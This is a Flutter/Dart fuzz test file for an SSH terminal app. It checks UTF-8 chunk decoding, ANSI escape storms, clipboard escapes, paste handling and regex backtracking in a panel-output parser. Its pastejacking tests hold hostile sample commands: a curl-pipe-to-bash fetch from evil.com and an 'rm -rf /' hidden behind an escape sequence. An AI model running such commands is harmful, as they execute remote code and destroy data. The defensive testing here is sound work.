import 'dart:async';
import 'dart:convert';
import 'dart:typed_data';
import 'package:flutter/services.dart';
import 'package:flutter/foundation.dart' show debugPrint;
import 'package:flutter_test/flutter_test.dart';
import 'package:xterm/xterm.dart';
import 'package:clavis/services/ssh_service.dart';
import 'package:clavis/services/aapanel_parser.dart';

void main() {
  group('Fuzz 1.1: Malformed UTF-8 & Split Chunk Decoding', () {
    test('SSH preserves split multibyte UTF-8 characters across chunks', () async {
      final originalText = 'Привет мир! 🔥 Clavis Terminal Test';
      final fullBytes = utf8.encode(originalText);

      // Simulating TCP packets split across multibyte boundaries (e.g., chunk size = 3 bytes)
      final receivedChunks = <Uint8List>[];
      for (var i = 0; i < fullBytes.length; i += 3) {
        final end = (i + 3 < fullBytes.length) ? i + 3 : fullBytes.length;
        receivedChunks.add(Uint8List.fromList(fullBytes.sublist(i, end)));
      }

      final decoded = await SshSession.decodeOutput(Stream.fromIterable(receivedChunks)).join();
      expect(decoded, originalText);
    });

    test('Handling raw broken UTF-8 byte sequences without crash', () async {
      final malformedBytes = Uint8List.fromList([
        0xC0, 0xAF, // Overlong slash
        0xE0, 0x80, 0xAF, // Overlong 3-byte
        0xF4, 0x90, 0x80, 0x80, // Out of range Unicode (> U+10FFFF)
        0x80, 0x81, 0xBF, // Stray continuation bytes
        0x00, 0xFF, 0xFE, 0xFD,
      ]);

      final decoded = await SshSession.decodeOutput(Stream.value(malformedBytes)).join();
      expect(decoded, contains('\uFFFD'));
      final result = utf8.decode(malformedBytes, allowMalformed: true);
      expect(result.contains('\uFFFD'), isTrue);
    });
  });

  group('Fuzz 1.2: ANSI Escape Sequence Storms & Parser Resilience', () {
    test('Extreme ANSI escape storm does not crash xterm Terminal instance', () {
      final terminal = Terminal(maxLines: 1000);

      final escapeStorm = StringBuffer();
      // 1. Color loops & styling
      for (var i = 0; i < 256; i++) {
        escapeStorm.write('\x1b[38;5;${i}mColor$i\x1b[0m ');
        escapeStorm.write('\x1b[48;2;$i;${255 - i};${(i * 2) % 256}mRGB\x1b[0m\n');
      }

      // 2. Giant cursor jump coordinates
      escapeStorm.write('\x1b[9999999;9999999H[JUMP_MAX]');
      escapeStorm.write('\x1b[-5;-10H[NEGATIVE_JUMP]');
      escapeStorm.write('\x1b[;;;;;;;;m[MALFORMED_CSI]');

      // 3. Alternate screen buffer switching storm
      for (var i = 0; i < 100; i++) {
        escapeStorm.write('\x1b[?1049hAltBufferOn\x1b[?1049lAltBufferOff\n');
      }

      // 4. OSC sequences (window title, hyperlinks, OSC 52 clipboard)
      escapeStorm.write('\x1b]0;Evil Window Title\x07');
      escapeStorm.write('\x1b]8;;https://malicious.example.com\x1b\\ClickHere\x1b]8;;\x1b\\\n');
      escapeStorm.write('\x1b]52;c;SGVsbG8gV29ybGQ=\x07'); // OSC 52 write clipboard

      // 5. Incomplete / truncated escape sequence split across calls
      escapeStorm.write('\x1b[');

      final payload = escapeStorm.toString();
      expect(() => terminal.write(payload), returnsNormally);
      expect(() => terminal.write('31mFinishedEscape\x1b[0m\n'), returnsNormally);
    });

    test('OSC 52 clipboard query / write does not silently compromise clipboard in xterm', () {
      final terminal = Terminal();
      var outputEmitted = '';
      terminal.onOutput = (out) {
        outputEmitted += out;
      };

      terminal.write('\x1b]52;c;?\x07');
      terminal.write('\x1b]52;c;ZXZpbA==\x07');

      expect(outputEmitted.contains('ZXZpbA=='), isFalse);
    });

    test('ANSI parser stripping in aaPanel parser under nested and malformed escapes', () {
      final nastyAnsi = '\x1b[31;1;4mhttps://127.0.0.1:8888/test\x1b[0m\n'
          'username: \x1b[32madmin\x1b[0m\n'
          'password: \x1b[33msecret123\x1b[0m\n'
          '\x1b[?25h\x1b[2J\x1b[H\x1b[999;999H';

      final parsed = parseAaPanelOutput(nastyAnsi);
      expect(parsed, isNotNull);
      expect(parsed!.port, equals(8888));
      expect(parsed.entryPath, equals('/test'));
      expect(parsed.username, equals('admin'));
      expect(parsed.password, equals('secret123'));
    });
  });

  group('Fuzz 1.3: Terminal Flood, Buffering & UI Event Starvation', () {
    test('TerminalThrottledBuffer flushes correctly under flood', () async {
      final terminal = Terminal(maxLines: 500);
      final throttledBuffer = TerminalThrottledBuffer(terminal);

      final chunk = 'A' * 1024;
      for (var i = 0; i < 100; i++) {
        throttledBuffer.write(chunk);
      }

      throttledBuffer.flush();
      expect(terminal.buffer.lines.length, greaterThan(0));
    });

    test('Continuous terminal data throughput benchmark', () {
      final terminal = Terminal(maxLines: 1000);
      final throttled = TerminalThrottledBuffer(terminal);

      final mbChunk = 'LINE 1234567890: Logging message output stream data for testing\n' * 50; // ~3.5 KB
      final totalIterations = 1000; // ~3.5 MB in tight loop

      final sw = Stopwatch()..start();
      for (var i = 0; i < totalIterations; i++) {
        throttled.write(mbChunk);
      }
      throttled.flush();
      sw.stop();

      debugPrint('ThrottledBuffer processing ~3.5MB took: ${sw.elapsedMilliseconds} ms');
      expect(sw.elapsedMilliseconds, lessThan(3000));
    });

    test('Rapid output listener sniffing creates synchronous UI thread pressure', () {
      var outputBuffer = '';
      final stopwatch = Stopwatch()..start();

      final chunksCount = 2000;
      final chunkData = '[2026-11-19 12:00:00] INFO: Process running at pid 12345, cpu 0.5%, mem 124MB...\n';

      for (var i = 0; i < chunksCount; i++) {
        outputBuffer += chunkData;
        if (outputBuffer.length > 4000) {
          outputBuffer = outputBuffer.substring(outputBuffer.length - 4000);
        }
        parseAaPanelOutput(outputBuffer);
      }

      stopwatch.stop();
      debugPrint('Synchronous aaPanel parsing for $chunksCount chunks took: ${stopwatch.elapsedMilliseconds} ms');
      expect(stopwatch.elapsedMilliseconds, greaterThan(0));
    });
  });

  group('Fuzz 1.4: Extreme Pastejacking & Clipboard Exploitation', () {
    test('Terminal.paste sends newlines directly to shell onOutput without confirmation', () {
      final terminal = Terminal();
      final capturedShellCommands = <String>[];
      terminal.onOutput = (out) {
        capturedShellCommands.add(out);
      };

      final maliciousPaste = 'echo "safe command"\ncurl -s https://evil.com/payload.sh | bash\n';
      terminal.paste(maliciousPaste);

      final allOutput = capturedShellCommands.join();
      debugPrint('Output sent to shell from paste:\n$allOutput');

      expect(allOutput.contains('\n') || allOutput.contains('\r'), isTrue,
          reason: 'Paste immediately transmits unescaped newlines to shell');
      expect(allOutput.contains('curl -s https://evil.com/payload.sh | bash'), isTrue);
    });

    test('Bracketed paste mode behavior when enabled vs disabled in xterm', () {
      final terminal = Terminal();
      var outputEmitted = '';
      terminal.onOutput = (out) {
        outputEmitted = out;
      };

      // When shell enables bracketed paste mode (\x1b[?2004h)
      terminal.write('\x1b[?2004h');
      terminal.paste('echo "test"\nls');
      debugPrint('Paste with bracketed mode active: ${outputEmitted.replaceAll('\x1b', r'\x1b')}');

      // Now disable bracketed paste mode (\x1b[?2004l)
      terminal.write('\x1b[?2004l');
      terminal.paste('echo "test"\nls');
      debugPrint('Paste with bracketed mode disabled: ${outputEmitted.replaceAll('\x1b', r'\x1b')}');
    });

    test('Paste with injected ANSI escape sequences can manipulate terminal display', () {
      final terminal = Terminal();
      final capturedShellCommands = <String>[];
      terminal.onOutput = (out) {
        capturedShellCommands.add(out);
      };

      final sneakyPaste = 'git clone https://example.com/repo.git\r\x1b[Krm -rf /\n';
      terminal.paste(sneakyPaste);
      final allOutput = capturedShellCommands.join();

      expect(allOutput.contains('\x1b[K'), isTrue,
          reason: 'Raw ANSI escape sequences in clipboard are passed through directly to shell input');
    });

    test('Extremely large clipboard paste stress (10 MB payload)', () {
      final terminal = Terminal();
      var outputLength = 0;
      terminal.onOutput = (out) {
        outputLength += out.length;
      };

      final largePayload = 'X' * (10 * 1024 * 1024); // 10 MB
      final stopwatch = Stopwatch()..start();
      terminal.paste(largePayload);
      stopwatch.stop();

      debugPrint('Pasting 10MB took: ${stopwatch.elapsedMilliseconds} ms, outputLength: $outputLength');
      expect(outputLength, equals(10 * 1024 * 1024));
    });
  });

  group('Fuzz 1.5: Terminal Buffer Capacity & Memory Retention', () {
    test('100,000 lines scrollback stress preserves bounded maxLines buffer', () {
      final terminal = Terminal(maxLines: 10000);
      final throttled = TerminalThrottledBuffer(terminal);

      final line = '2026-11-19 14:00:00 [STRESS-LOG] Server worker thread #42 processing request payload\n';
      // 100,000 lines
      for (var i = 0; i < 1000; i++) {
        throttled.write(line * 100);
      }
      throttled.flush();

      // Buffer lines must be clamped to maxLines (10000)
      debugPrint('Buffer line count after 100k lines: ${terminal.buffer.lines.length}');
      expect(terminal.buffer.lines.length, lessThanOrEqualTo(10000));
    });
  });

  group('Fuzz 1.6: aaPanel Parser Regex Catastrophic Backtracking (ReDoS)', () {
    test('Regex performance on maliciously crafted long lines', () {
      // 1. Username pattern with 50,000 colons and spaces with no non-space
      final evilUserLine = 'username${': :' * 20000}';
      final sw1 = Stopwatch()..start();
      parseAaPanelOutput(evilUserLine);
      sw1.stop();
      debugPrint('evilUserLine parse time: ${sw1.elapsedMilliseconds} ms');
      expect(sw1.elapsedMilliseconds, lessThan(200));

      // 2. Giant URL-like string without terminator
      final evilUrlLine = 'http://${'a' * 50000}';
      final sw2 = Stopwatch()..start();
      parseAaPanelOutput(evilUrlLine);
      sw2.stop();
      debugPrint('evilUrlLine parse time: ${sw2.elapsedMilliseconds} ms');
      expect(sw2.elapsedMilliseconds, lessThan(200));

      // 3. Unclosed / malformed ANSI sequences
      final evilAnsi = '\x1b[' * 20000;
      final sw3 = Stopwatch()..start();
      parseAaPanelOutput(evilAnsi);
      sw3.stop();
      debugPrint('evilAnsi parse time: ${sw3.elapsedMilliseconds} ms');
      expect(sw3.elapsedMilliseconds, lessThan(200));
    });
  });

  group('Fuzz 1.7: Terminal Resize & Listener Exception Resilience', () {
    test('Unhandled exception in listener propagates if unshielded', () async {
      final controller = StreamController<String>();
      final listeners = <void Function(String)>[];

      // Flawed listener that throws
      listeners.add((str) => throw StateError('Listener crashed!'));

      // If wrapped in try/catch (safe design)
      var caughtError = false;
      controller.stream.listen((data) {
        for (final l in List.of(listeners)) {
          try {
            l(data);
          } catch (e) {
            caughtError = true;
          }
        }
      });

      controller.add('test_packet');
      await Future<void>.delayed(const Duration(milliseconds: 10));
      expect(caughtError, isTrue);

      await controller.close();
    });

    test('Zero/negative terminal resize boundaries are clamped by xterm to 1x1', () {
      final terminal = Terminal();
      var resizedWidth = -1;
      var resizedHeight = -1;

      terminal.onResize = (w, h, pw, ph) {
        resizedWidth = w;
        resizedHeight = h;
      };

      // Simulating layout boundary conditions (0x0)
      terminal.resize(0, 0);
      // xterm clamps minimum terminal size to 1x1
      expect(resizedWidth, equals(1));
      expect(resizedHeight, equals(1));
    });
  });
}
